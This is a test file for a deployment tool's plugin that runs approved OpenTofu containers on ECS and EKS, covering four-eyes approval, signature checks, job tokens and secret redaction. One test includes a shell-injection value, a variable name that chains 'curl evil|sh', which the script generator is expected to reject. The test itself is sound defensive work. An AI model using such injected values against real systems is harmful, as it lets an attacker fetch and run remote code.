"""Governed runners (plugins/governed_runner): definitions, four-eyes, launching an
OpenTofu container on ECS and EKS against fake AWS clients, the job channel the
container uses, and what the deployment record keeps."""

import asyncio
import base64
import json
from datetime import datetime
from types import SimpleNamespace

import pytest
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from fastapi import FastAPI
from fastapi.testclient import TestClient
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

from audit_log import AuditLog
from core.db import get_db
from core.security import require_role
from plugins.governed_runner import aws, definitions, environments, jobs
from plugins.governed_runner.models import RunnerDecision, RunnerLaunch, RunnerProposal
from plugins.governed_runner.plugin import GovernedRunnerPlugin, ProposalInput, RunnerError

DIGEST = "sha256:" + "ab" * 32
ACCOUNT = "123456789012"
ROLE = f"arn:aws:iam::{ACCOUNT}:role/diffplane-launcher"
STG_ACCOUNT = "210987654321"
# What the Helm chart's governedRunner.environments renders into GOVERNED_RUNNER_ENVIRONMENTS.
ENVIRONMENTS = [
    {"name": "prod", "account_id": ACCOUNT, "region": "eu-central-1", "role_arn": ROLE, "external_id": "dp-ext",
     "deploy_environments": ["production"], "description": "Production"},
    {"name": "stg", "account_id": STG_ACCOUNT, "region": "eu-central-1",
     "role_arn": f"arn:aws:iam::{STG_ACCOUNT}:role/diffplane-launcher", "external_id": "dp-stg"},
]
ECS = {"environment": "prod", "account_id": ACCOUNT, "region": "eu-central-1", "role_arn": ROLE, "external_id": "dp-ext",
       "cluster": "runners", "image": f"{ACCOUNT}.dkr.ecr.eu-central-1.amazonaws.com/tofu:1.11",
       "image_digest": DIGEST, "env": {"TF_PLUGIN_CACHE_DIR": "/opt/cache"}, "subnets": ["subnet-0123456789abcdef0"],
       "security_groups": ["sg-0123456789abcdef0"], "timeout_minutes": 1}
ARCHIVE = b"\x1f\x8bfake-archive-of-the-approved-commit"
STATE_PASSWORD = "state-backend-password-9f8e7d"


def _key():
    raw = Ed25519PrivateKey.generate().private_bytes(
        serialization.Encoding.Raw, serialization.PrivateFormat.Raw, serialization.NoEncryption())
    return base64.b64encode(raw).decode()


@pytest.fixture(autouse=True)
def signing(monkeypatch):
    for name in ("ATTESTATION_SIGNING_KEY", "GOVERNANCE_TRUSTED_PUBLIC_KEYS", "REQUIRE_GOVERNANCE_SIGNATURES"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("SIGNER_BACKEND", "local")
    monkeypatch.setenv("GOVERNANCE_SIGNING_KEY", _key())
    monkeypatch.setenv("DIFFPLANE_ENV", "PRODUCTION")
    monkeypatch.setenv("GOVERNED_RUNNER_URL", "https://diffplane.internal.example")
    monkeypatch.delenv("DEPLOY_REQUIRE_GOVERNED_RUNNER", raising=False)
    monkeypatch.setenv("GOVERNED_RUNNER_ENVIRONMENTS", json.dumps(ENVIRONMENTS))
    from core.settings import settings
    monkeypatch.setattr(settings, "deployment_poll_interval_seconds", 0)


@pytest.fixture
def db():
    engine = create_engine("sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool)
    from sqlalchemy.dialects.postgresql import JSONB
    from sqlalchemy.ext.compiler import compiles

    @compiles(JSONB, "sqlite")
    def _jsonb(element, compiler, **kw):
        return "JSON"

    from core.models import Deployment
    for model in (RunnerProposal, RunnerDecision, RunnerLaunch, AuditLog, Deployment):
        model.__table__.create(engine)
    session = sessionmaker(bind=engine)()
    yield session
    session.close()


@pytest.fixture
def plugin():
    p = GovernedRunnerPlugin()
    p.setup()
    return p


def user(name, role="admin"):
    return {"username": name, "role": role}


def approved_runner(db, plugin, runner_id="tofu-prod", kind="ecs", definition=None, by="alice", approver="bob"):
    v = plugin.propose(db, user(by), ProposalInput(runner_id=runner_id, kind=kind,
                                                   definition=definition or ECS, reason="prod account runner"))
    plugin.decide(db, v["id"], "approved", user(approver), "looks right")
    return v


# --- definitions ----------------------------------------------------------------------

@pytest.mark.parametrize("name", ["DB_PASSWORD", "GITLAB_TOKEN", "aws_secret_thing", "API_KEY", "PRIVATE_KEY_PEM"])
def test_secret_looking_variables_are_refused(name):
    with pytest.raises(definitions.DefinitionError, match="looks like a secret"):
        definitions.validate("ecs", {**ECS, "env": {name: "x"}})


@pytest.mark.parametrize("name", ["DIFFPLANE_JOB_TOKEN", "AWS_REGION", "TF_HTTP_ADDRESS"])
def test_variables_diffplane_sets_cannot_be_overridden(name):
    with pytest.raises(definitions.DefinitionError, match="set by Diffplane"):
        definitions.validate("ecs", {**ECS, "env": {name: "x"}})


def test_role_must_be_in_the_runners_account():
    with pytest.raises(definitions.DefinitionError, match="not 123456789012"):
        definitions.validate("ecs", {**ECS, "role_arn": "arn:aws:iam::999999999999:role/x"})


# --- AWS environments from the Helm chart ------------------------------------------------

@pytest.mark.parametrize("bad, match", [
    ([{**ENVIRONMENTS[0]}, {**ENVIRONMENTS[0]}], "twice"),
    ([{**ENVIRONMENTS[0], "account_id": 1.2e11}], "12 digits"),
    ([{**ENVIRONMENTS[0], "role_arn": f"arn:aws:iam::{STG_ACCOUNT}:role/x"}], "not 123456789012"),
    ([{**ENVIRONMENTS[0], "name": "Prod EU"}], "lowercase"),
    ({"prod": {}}, "JSON list"),
    ("[", "not JSON"),
])
def test_a_wrong_environment_list_is_refused(bad, match):
    with pytest.raises(environments.AwsEnvironmentError, match=match):
        environments.load(bad if isinstance(bad, str) else json.dumps(bad))


def test_the_role_comes_from_the_helm_chart_not_the_form(db, plugin):
    v = plugin.propose(db, user("alice"), ProposalInput(
        runner_id="tofu-stg", kind="ecs", reason="staging runner",
        definition={**ECS, "environment": "stg", "account_id": "999999999999",
                    "role_arn": "arn:aws:iam::999999999999:role/admin", "external_id": None}))
    d = v["definition"]
    assert (d["account_id"], d["role_arn"], d["external_id"]) == (
        STG_ACCOUNT, f"arn:aws:iam::{STG_ACCOUNT}:role/diffplane-launcher", "dp-stg")


@pytest.mark.parametrize("environment, match", [("sandbox", "not in the Helm chart"), (None, "not in the Helm chart")])
def test_only_environments_the_chart_lists_can_be_proposed(db, plugin, environment, match):
    from fastapi import HTTPException
    with pytest.raises(HTTPException) as e:
        plugin.propose(db, user("alice"), ProposalInput(runner_id="tofu-x", kind="ecs", reason="other",
                                                        definition={**ECS, "environment": environment}))
    assert e.value.status_code == 422 and match in e.value.detail


def test_without_environments_in_the_chart_no_aws_runner_can_be_proposed(db, plugin, monkeypatch):
    monkeypatch.delenv("GOVERNED_RUNNER_ENVIRONMENTS")
    from fastapi import HTTPException
    with pytest.raises(HTTPException, match="No AWS environments are configured"):
        plugin.propose(db, user("alice"), ProposalInput(runner_id="tofu-prod", kind="ecs", definition=ECS, reason="x y"))
    # Receptor runners do not use AWS.
    approved_runner(db, plugin, "ansible-dc1", "receptor", {"node_id": "ansible-runner-dc1"})


def test_image_must_be_pinned_and_fargate_needs_a_subnet():
    with pytest.raises(definitions.DefinitionError, match="image_digest"):
        definitions.validate("ecs", {**ECS, "image_digest": "latest"})
    with pytest.raises(definitions.DefinitionError, match="subnet"):
        definitions.validate("ecs", {**ECS, "subnets": []})


def test_an_image_given_with_its_digest_keeps_only_the_reference():
    d = definitions.validate("ecs", {**ECS, "image": f"{ECS['image']}@{DIGEST}"})
    assert d.pinned_image() == f"{ECS['image']}@{DIGEST}"


# --- four-eyes -------------------------------------------------------------------------

def test_a_runner_is_usable_only_once_another_admin_approves(db, plugin):
    v = plugin.propose(db, user("alice"), ProposalInput(runner_id="tofu-prod", kind="ecs", definition=ECS, reason="new"))
    with pytest.raises(RunnerError, match="no approved version"):
        plugin.in_force(db, "tofu-prod")
    from fastapi import HTTPException
    with pytest.raises(HTTPException) as e:
        plugin.decide(db, v["id"], "approved", user("alice"), None)
    assert e.value.status_code == 403
    plugin.decide(db, v["id"], "approved", user("bob"), None)
    p, d, defn = plugin.in_force(db, "tofu-prod")
    assert (p.id, d.decided_by, defn.pinned_image()) == (v["id"], "bob", f"{ECS['image']}@{DIGEST}")
    assert d.signature


def test_a_new_version_replaces_the_old_only_when_approved(db, plugin):
    approved_runner(db, plugin)
    v2 = plugin.propose(db, user("carol"), ProposalInput(runner_id="tofu-prod", kind="ecs",
                                                         definition={**ECS, "image_digest": "sha256:" + "cd" * 32},
                                                         reason="tofu 1.12"))
    assert plugin.in_force(db, "tofu-prod")[2].image_digest == DIGEST
    plugin.decide(db, v2["id"], "approved", user("alice"), None)
    assert plugin.in_force(db, "tofu-prod")[2].image_digest == "sha256:" + "cd" * 32


def test_a_forged_decision_makes_the_runner_unusable_not_the_old_version(db, plugin):
    approved_runner(db, plugin)
    p = db.query(RunnerProposal).one()
    # Someone with database access swaps the definition (the image) after approval.
    db.execute(RunnerProposal.__table__.update().values(definition=p.definition.replace(DIGEST, "sha256:" + "00" * 32)))
    db.commit()
    db.expire_all()
    with pytest.raises(RunnerError, match="invalid signature"):
        plugin.in_force(db, "tofu-prod")


def test_retiring_needs_approval_too(db, plugin):
    approved_runner(db, plugin)
    r = plugin.propose(db, user("bob"), ProposalInput(runner_id="tofu-prod", kind="ecs", retire=True, reason="account closed"))
    plugin.in_force(db, "tofu-prod")
    plugin.decide(db, r["id"], "approved", user("carol"), None)
    with pytest.raises(RunnerError, match="retired"):
        plugin.in_force(db, "tofu-prod")


def test_receptor_runner_gives_the_node(db, plugin):
    approved_runner(db, plugin, "ansible-dc1", "receptor", {"node_id": "ansible-runner-dc1", "datacenter": "dc1"})
    node, info = plugin.receptor_node(db, "ansible-dc1")
    assert node == "ansible-runner-dc1" and info["approved_by"] == "bob" and info["datacenter"] == "dc1"
    approved_runner(db, plugin)
    with pytest.raises(RunnerError, match="receptor runner"):
        plugin.receptor_node(db, "tofu-prod")


# --- ECS task definitions --------------------------------------------------------------

class FakeEcs:
    def __init__(self, image="old/image:1"):
        self.td = {"taskDefinitionArn": "arn:aws:ecs:eu-central-1:123456789012:task-definition/gitlab-runner:4",
                   "family": "gitlab-runner", "taskRoleArn": "arn:aws:iam::123456789012:role/gitlab-runner-task-role",
                   "executionRoleArn": "arn:aws:iam::123456789012:role/gitlab-runner-execution-role",
                   "networkMode": "awsvpc", "requiresCompatibilities": ["FARGATE"], "cpu": "1024", "memory": "2048",
                   "status": "ACTIVE", "revision": 4,
                   "containerDefinitions": [{"name": "runner", "image": image, "essential": True,
                                             "secrets": [{"name": "GITLAB_TOKEN", "valueFrom": "arn:aws:secretsmanager:x"}]}]}
        self.registered, self.runs, self.stops, self.describes = [], [], [], 0
        self.on_describe = None
        self.exit_code = 0
        self.never_stops = False

    def describe_task_definition(self, taskDefinition):
        return {"taskDefinition": self.td}

    def register_task_definition(self, **kwargs):
        self.registered.append(kwargs)
        self.td = {**self.td, **kwargs, "taskDefinitionArn": self.td["taskDefinitionArn"][:-1] + "5"}
        return {"taskDefinition": self.td}

    def run_task(self, **kwargs):
        self.runs.append(kwargs)
        return {"tasks": [{"taskArn": "arn:aws:ecs:eu-central-1:123456789012:task/runners/abc"}], "failures": []}

    def describe_tasks(self, cluster, tasks):
        self.describes += 1
        if self.on_describe and self.describes == 1:
            self.on_describe(self.runs[-1])
        if self.never_stops:
            return {"tasks": [{"lastStatus": "RUNNING", "containers": [{"name": "runner"}]}]}
        return {"tasks": [{"lastStatus": "STOPPED", "stoppedReason": "Essential container in task exited",
                           "containers": [{"name": "runner", "exitCode": self.exit_code}]}]}

    def stop_task(self, **kwargs):
        self.stops.append(kwargs)


def test_registered_revision_changes_only_the_image():
    ecs = FakeEcs()
    defn = definitions.validate("ecs", ECS)
    arn = aws.ecs_task_definition(ecs, defn)
    assert arn.endswith(":5")
    new = ecs.registered[0]
    assert new["containerDefinitions"][0]["image"] == defn.pinned_image()
    # Roles and secrets are carried over untouched; Diffplane never learns their values.
    assert new["containerDefinitions"][0]["secrets"] == [{"name": "GITLAB_TOKEN", "valueFrom": "arn:aws:secretsmanager:x"}]
    assert new["taskRoleArn"].endswith("gitlab-runner-task-role")
    assert "status" not in new and "revision" not in new


def test_without_registering_the_task_definition_must_already_run_the_approved_image():
    defn = definitions.validate("ecs", {**ECS, "register_task_definition": False})
    with pytest.raises(aws.LaunchError, match="not the approved"):
        aws.ecs_task_definition(FakeEcs(), defn)
    assert aws.ecs_task_definition(FakeEcs(image=defn.pinned_image()), defn).endswith(":4")


# --- a whole OpenTofu deployment on ECS -------------------------------------------------

@pytest.fixture
def deployment(db):
    from core.models import Deployment
    config = {"executor": "terraform", "repository": "https://gitlab.test/acme/infra", "commit_sha": "c0ffee" * 6 + "abcd",
              "source": {"platform": "gitlab", "project_id": 7},
              "settings": {"runner_id": "tofu-prod", "working_dir": "envs/prod", "command": "apply",
                           "variables": {"replicas": 3}}}
    d = Deployment(deployment_id="dep-42", change_id="CHG-1", environment="production", status="running",
                   executor="terraform", executor_config=json.dumps(config), triggered_by="dave",
                   triggered_at=datetime.utcnow())
    db.add(d)
    db.commit()
    return d


@pytest.fixture
def container(db, plugin, monkeypatch):
    """The fake AWS session and a client for the job endpoints, as the container calls them."""
    app = FastAPI()
    app.include_router(plugin.router, prefix="/api/plugins/governed_runner")
    app.dependency_overrides[get_db] = lambda: db
    client = TestClient(app)
    ecs = FakeEcs()
    session = SimpleNamespace(client=lambda name, **kw: ecs)
    assumed = []

    def fake_assume(defn, **kwargs):
        assumed.append(kwargs)
        return session, {"account_id": defn.account_id, "region": defn.region, "role_arn": defn.role_arn,
                         "session_name": aws.session_name(kwargs["deployment_id"]),
                         "assumed_role_arn": f"arn:aws:sts::{ACCOUNT}:assumed-role/diffplane-launcher/diffplane-dep-42",
                         "source_identity": kwargs.get("requested_by")}
    monkeypatch.setattr(aws, "assume", fake_assume)

    async def fake_fetch(config):
        return ARCHIVE
    import services.executors as executors
    monkeypatch.setattr(executors, "fetch_source", fake_fetch)
    return SimpleNamespace(client=client, ecs=ecs, assumed=assumed)


def env_of(run):
    return {e["name"]: e["value"] for e in run["overrides"]["containerOverrides"][0]["environment"]}


def behave(c, exit_code=0, report=None, fetch_source=True):
    """What Diffplane's bootstrap and job script do inside the container."""
    def run(task):
        env = env_of(task)
        auth = {"Authorization": f"Bearer {env['DIFFPLANE_JOB_TOKEN']}"}
        base = f"/api/plugins/governed_runner/jobs/{env['DIFFPLANE_JOB_ID']}"
        c.script = c.client.get(f"{base}/script", headers=auth).text
        if fetch_source:
            r = c.client.get(f"{base}/source", headers=auth)
            assert r.content == ARCHIVE
        log = f"tofu apply ... TF_HTTP_PASSWORD={STATE_PASSWORD} token={env['DIFFPLANE_JOB_TOKEN']}\nApply complete!"
        c.client.post(f"{base}/log", headers=auth, content=log.encode())
        c.client.post(f"{base}/finish", headers=auth, json={"exit_code": exit_code if report is None else report})
        c.token, c.base = env["DIFFPLANE_JOB_TOKEN"], base
    return run


def run(plugin, deployment, db, backend=None):
    async def heartbeat():
        return None
    return asyncio.run(plugin.run_opentofu(deployment, json.loads(deployment.executor_config), db,
                                           backend=backend, heartbeat=heartbeat))


BACKEND = {"type": "http", "address": "http://app:8080/api/plugins/tfstate_backend/state/prod?tx=t1",
           "username": "tx-t1", "password": STATE_PASSWORD}


def test_an_approved_runner_runs_one_deployment_end_to_end(db, plugin, deployment, container):
    approved_runner(db, plugin)
    container.ecs.on_describe = behave(container)
    result = run(plugin, deployment, db, BACKEND)

    assert result["state"] == "succeeded", result
    task = container.ecs.runs[0]
    env = env_of(task)
    # Only the job's coordinates and the definition's plain variables go to AWS.
    assert set(env) == {"DIFFPLANE_URL", "DIFFPLANE_JOB_ID", "DIFFPLANE_JOB_TOKEN", "TF_PLUGIN_CACHE_DIR"}
    assert STATE_PASSWORD not in json.dumps(task)
    assert task["overrides"]["containerOverrides"][0]["command"] == jobs.BOOTSTRAP
    assert task["networkConfiguration"]["awsvpcConfiguration"]["assignPublicIp"] == "DISABLED"
    assert container.assumed[0]["requested_by"] == "dave" and container.assumed[0]["deployment_id"] == "dep-42"

    # The script carries the state credentials to the container, and the address as runners reach Diffplane.
    assert STATE_PASSWORD in container.script
    assert "https://diffplane.internal.example/api/plugins/tfstate_backend/state/prod?tx=t1" in container.script
    assert "TF_VAR_replicas=3" in container.script and "envs/prod" in container.script

    # The log keeps neither the state password nor the job token.
    assert STATE_PASSWORD not in result["logs"] and container.token not in result["logs"]
    assert "Apply complete!" in result["logs"]

    launch = db.query(RunnerLaunch).one()
    assert launch.status == "finished" and launch.exit_code == 0
    assert launch.token_sha256 is None and launch.job_secrets is None   # nothing left to steal
    assert launch.source_sha256
    # The finished job's token no longer works.
    assert container.client.get(f"{container.base}/script",
                                headers={"Authorization": f"Bearer {container.token}"}).status_code == 401

    runner = result["summary"]["runner"]
    assert runner["approved_by"] == "bob" and runner["proposed_by"] == "alice" and runner["decision_signed"]
    assert runner["image"].endswith(DIGEST) and runner["external_id"].endswith("/abc")
    assert runner["aws_session"]["source_identity"] == "dave"

    from services.deployment_records import runner_section
    section = runner_section(runner)
    assert section["source_sha256"] == launch.source_sha256 and section["task_definition_arn"].endswith(":5")
    assert STATE_PASSWORD not in json.dumps(section)


def test_a_wrong_token_is_refused_and_audited(db, plugin, deployment, container):
    approved_runner(db, plugin)

    def intruder(task):
        env = env_of(task)
        r = container.client.get(f"/api/plugins/governed_runner/jobs/{env['DIFFPLANE_JOB_ID']}/script",
                                 headers={"Authorization": "Bearer guessed"})
        assert r.status_code == 401
    container.ecs.on_describe = intruder
    result = run(plugin, deployment, db)
    assert result["state"] == "failed"     # exited 0 but never downloaded the approved source
    assert "without downloading the approved source" in result["error"]
    assert db.query(AuditLog).filter(AuditLog.action == "runner.job", AuditLog.status == "denied").count() == 1


def test_the_platforms_exit_code_decides_not_the_jobs_report(db, plugin, deployment, container):
    approved_runner(db, plugin)
    container.ecs.exit_code = 1
    container.ecs.on_describe = behave(container, report=0)
    result = run(plugin, deployment, db)
    assert result["state"] == "failed"
    assert "reported exit code 0, the platform 1" in result["error"]


def test_a_runner_that_does_not_stop_in_time_is_stopped(db, plugin, deployment, container, monkeypatch):
    approved_runner(db, plugin)
    container.ecs.never_stops = True
    import plugins.governed_runner.plugin as mod
    clock = iter(range(0, 10_000, 30))
    monkeypatch.setattr(mod.time, "monotonic", lambda: next(clock))
    result = run(plugin, deployment, db)
    assert result["state"] == "timeout"
    assert container.ecs.stops and container.ecs.stops[0]["task"].endswith("/abc")


def test_nothing_starts_without_an_approved_version(db, plugin, deployment, container):
    plugin.propose(db, user("alice"), ProposalInput(runner_id="tofu-prod", kind="ecs", definition=ECS, reason="first"))
    with pytest.raises(RunnerError, match="no approved version"):
        run(plugin, deployment, db)
    assert not container.ecs.runs


def test_nothing_starts_without_a_runner_url(db, plugin, deployment, container, monkeypatch):
    approved_runner(db, plugin)
    monkeypatch.delenv("GOVERNED_RUNNER_URL")
    with pytest.raises(RunnerError, match="GOVERNED_RUNNER_URL"):
        run(plugin, deployment, db)


def test_a_role_changed_in_the_chart_stops_the_runner_until_reapproved(db, plugin, deployment, container, monkeypatch):
    approved_runner(db, plugin)
    moved = [{**ENVIRONMENTS[0], "role_arn": f"arn:aws:iam::{ACCOUNT}:role/other-launcher"}, ENVIRONMENTS[1]]
    monkeypatch.setenv("GOVERNED_RUNNER_ENVIRONMENTS", json.dumps(moved))
    with pytest.raises(RunnerError, match="changed since this version was approved"):
        run(plugin, deployment, db)
    assert not container.ecs.runs and not container.assumed
    assert "changed since" in plugin.overview(db)["runners"][0]["error"]
    assert db.query(AuditLog).filter(AuditLog.action == "runner.launch", AuditLog.status == "denied").count() == 1

    monkeypatch.setenv("GOVERNED_RUNNER_ENVIRONMENTS", json.dumps(ENVIRONMENTS[1:]))
    with pytest.raises(RunnerError, match="not in the Helm chart"):
        run(plugin, deployment, db)


def test_a_staging_deployment_cannot_run_on_a_production_runner(db, plugin, deployment, container):
    approved_runner(db, plugin)
    deployment.environment = "staging"
    db.commit()
    with pytest.raises(RunnerError, match="may not run in AWS environment prod"):
        run(plugin, deployment, db)
    assert not container.ecs.runs


def test_access_test_assumes_the_charts_role_whatever_the_form_says(db, plugin, monkeypatch):
    from plugins.governed_runner.plugin import AccessInput
    seen = []

    def fake_assume(acct, **kwargs):
        seen.append(acct)
        raise aws.LaunchError("stop here")
    monkeypatch.setattr(aws, "assume", fake_assume)
    r = plugin.test_access(db, user("alice"), AccessInput(kind="ecs", definition={
        "environment": "stg", "role_arn": "arn:aws:iam::999999999999:role/admin", "cluster": "runners"}))
    assert r["ok"] is False
    assert seen[0].role_arn == f"arn:aws:iam::{STG_ACCOUNT}:role/diffplane-launcher" and seen[0].external_id == "dp-stg"


def test_deploy_settings_without_a_runner_are_refused_when_required(monkeypatch):
    import services.executors as executors
    monkeypatch.setenv("DEPLOY_REQUIRE_GOVERNED_RUNNER", "true")
    out = asyncio.run(executors._run_terraform(SimpleNamespace(deployment_id="d"),
                                               {"settings": {"command": "apply", "working_dir": "."}}, None))
    assert out.state == "failed" and "DEPLOY_REQUIRE_GOVERNED_RUNNER" in out.error


def test_deploy_settings_accept_a_runner_per_datacenter():
    from services.deploy_config import validate
    s = validate("terraform", {"runner_id": "tofu-prod", "datacenters": {"eu": {"runner_id": "tofu-eu"}}})
    assert s["runner_id"] == "tofu-prod" and s["datacenters"]["eu"]["runner_id"] == "tofu-eu"
    assert validate("ansible", {"playbook": "site.yml", "runner_id": "ansible-dc1"})["runner_id"] == "ansible-dc1"


# --- EKS and the job script -------------------------------------------------------------

def test_eks_job_runs_the_pinned_image_with_secrets_by_name_only():
    defn = definitions.validate("eks", {**{k: v for k, v in ECS.items() if k not in ("subnets", "security_groups")},
                                        "secret_refs": ["tofu-prod-env"]})
    m = aws.eks_job_manifest(defn, {"DIFFPLANE_JOB_ID": "j1"}, jobs.BOOTSTRAP, "j1")
    pod = m["spec"]["template"]["spec"]
    c = pod["containers"][0]
    assert c["image"] == f"{ECS['image']}@{DIGEST}"
    assert c["envFrom"] == [{"secretRef": {"name": "tofu-prod-env"}}]
    assert pod["serviceAccountName"] == "gitlab-runner" and pod["restartPolicy"] == "Never"
    assert m["spec"]["backoffLimit"] == 0 and m["spec"]["activeDeadlineSeconds"] == 60
    assert c["securityContext"]["allowPrivilegeEscalation"] is False


def test_plan_runs_no_apply_and_workspaces_only_without_diffplane_state():
    base = {"job_id": "j", "deployment_id": "d", "commit_sha": "c", "runner_id": "r", "runner_version": 1,
            "working_dir": ".", "workspace": "prod"}
    plan = jobs.script({**base, "command": "plan"})
    assert "tofu plan" in plan and "tofu apply" not in plan and "workspace select" in plan
    apply = jobs.script({**base, "command": "apply", "state": {"address": "https://d/x"}},
                        {"TF_HTTP_PASSWORD": "pw"})
    assert "workspace select" not in apply and "-lock-timeout=10m" in apply and "diffplane.tfplan" in apply
    assert "export TF_HTTP_PASSWORD=pw" in apply


def test_script_refuses_variable_names_that_are_not_identifiers():
    """The value is quoted, the name is not: a name must not be able to add shell."""
    base = {"job_id": "j", "deployment_id": "d", "commit_sha": "c", "runner_id": "r", "runner_version": 1,
            "working_dir": ".", "command": "plan"}
    assert "export TF_VAR_region='eu west'" in jobs.script({**base, "variables": {"region": "eu west"}})
    with pytest.raises(ValueError):
        jobs.script({**base, "variables": {"x=1; curl evil|sh; y": "v"}})


def test_redact_hides_every_secret():
    assert definitions.redact("a hunter2xx b tok123", ["hunter2xx", "tok123", ""]) == "a *** b ***"
